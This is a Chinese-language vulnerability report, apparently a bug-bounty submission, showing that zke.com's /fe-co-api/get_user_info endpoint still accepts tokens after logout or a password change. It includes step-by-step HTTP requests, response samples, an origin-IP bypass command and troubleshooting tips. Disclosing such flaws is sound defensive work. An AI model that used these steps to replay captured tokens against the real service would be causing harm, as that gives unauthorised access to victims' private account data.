# zke.com 会话吊销部分失效（/fe-co-api 不认登出/改密）

## 1. 结论
| 面 | 登出后旧 token | 改密后旧 token |
|---|---|---|
| `/fe-ex-api/*`（PC） | 10002 失效 | 10002 失效 |
| App 网关（`/fe-task-api/*` 等） | 10002 失效 | 10002 失效 |
| `/fe-co-api/get_user_info`（www / mco / futuresappapi） | **仍 code 0，回吐私有字段** | **仍 code 0** |

`/fe-co-api` 只做 token→用户的长期映射校验，不查询会话吊销状态。实测登出 18 分钟、改密 15 分钟后仍 `code 0`，token 存活 3 小时以上。

影响：token 一旦经明文 HTTP 截获（同靶标另有传输层条目），受害者登出、改密都无法止损；三个入口任意一个可读。

## 2. 前置
- 自控普通账号（已绑 2FA）；
- 一枚 `exchange-token`（64 位 hex，请求头携带，不需要 Cookie）；
- 源站直连：`curl --noproxy '*' --resolve www.zke.com:443:<源站IP>`。

## 3. 复现
```http
### 0) 登录 + 二次验证铸 token T1
POST /fe-ex-api/encrypt/user/login_in
{"mobileNumber":"<account>","loginPword":"<b64(RSA(口令))>","verificationType":"3","cloudFlareToken":"<turnstile>","uaTime":"YYYY-MM-DD HH:mm:ss","token":""}
→ {"code":0,"data":{"token":"<T1>"}}
POST /fe-ex-api/user/confirm_login    {"token":"<T1>","googleCode":"<TOTP>"} → code 0

### 1) 基线：token 可读私有字段
GET /fe-co-api/get_user_info?originUid=<uid>&companyId=<cid>
exchange-token: <T1>
→ {"code":"0","msg":"Succeeded","data":{"uid":<uid>,"agentFlag":0,"bonusAmount":0,"companyId":<cid>,...}}

### 2) 主动登出（服务端接受）
POST /fe-ex-api/user/login_out
exchange-token: <T1>
Content-Type: application/json
{}
→ {"code":"0","msg":"Success","data":null}

### 3) 登出后重测（三个入口都打）
GET /fe-co-api/get_user_info?originUid=<uid>&companyId=<cid>
Host: www.zke.com              / mco.zke.com / futuresappapi.zke.com
exchange-token: <T1>
→ 仍 {"code":"0",...}                          ← 成立

### 4) 反向对照：同一 token 在会吊销的面
GET /fe-ex-api/common/user_info  (或 appapi /fe-task-api/reward_center_index)
exchange-token: <T1>
→ {"code":10002,...}                            ← 证明吊销已发生，只是没覆盖 /fe-co-api

### 5) 改密后复测
POST /fe-ex-api/encrypt/user/reset_password_step_three  {"token":"<step_one ticket>","loginPword":"<b64(RSA(新口令))>"} → code 0
（旧口令登录应 10019，新口令 code 0，证明改密真实生效）
再用改密前签发的 token 打 /fe-co-api 三入口 → 仍 code 0
```

## 4. 判据与阴性对照
- 成立：登出/改密后 `/fe-co-api` 三入口仍 `code 0` 且 `data.uid` 等于该 token 的属主。
- 无 token → `10002`；随机 64hex → `100106 User does not exist`（说明不是任意 token 放行）。
- 同一 token 在 `/fe-ex-api/common/user_info`、App 网关已 `10002`（说明吊销机制存在但覆盖不全）。

## 5. 失败时的常见原因
1. 只测 `/fe-ex-api`：那里会失效，会得出"吊销正常"的假阴性。
2. 先登出再重新登录：新 token 当然有效，必须用**登出前签发的同一个** token 复测。
3. 改密用的是同一会话的新 token：要用**改密前**签发的 T2。
4. 测试跨度太短：至少隔 15~20 分钟再复测，排除异步吊销延迟。
5. 未保留 Host / 走了边缘别的 pod。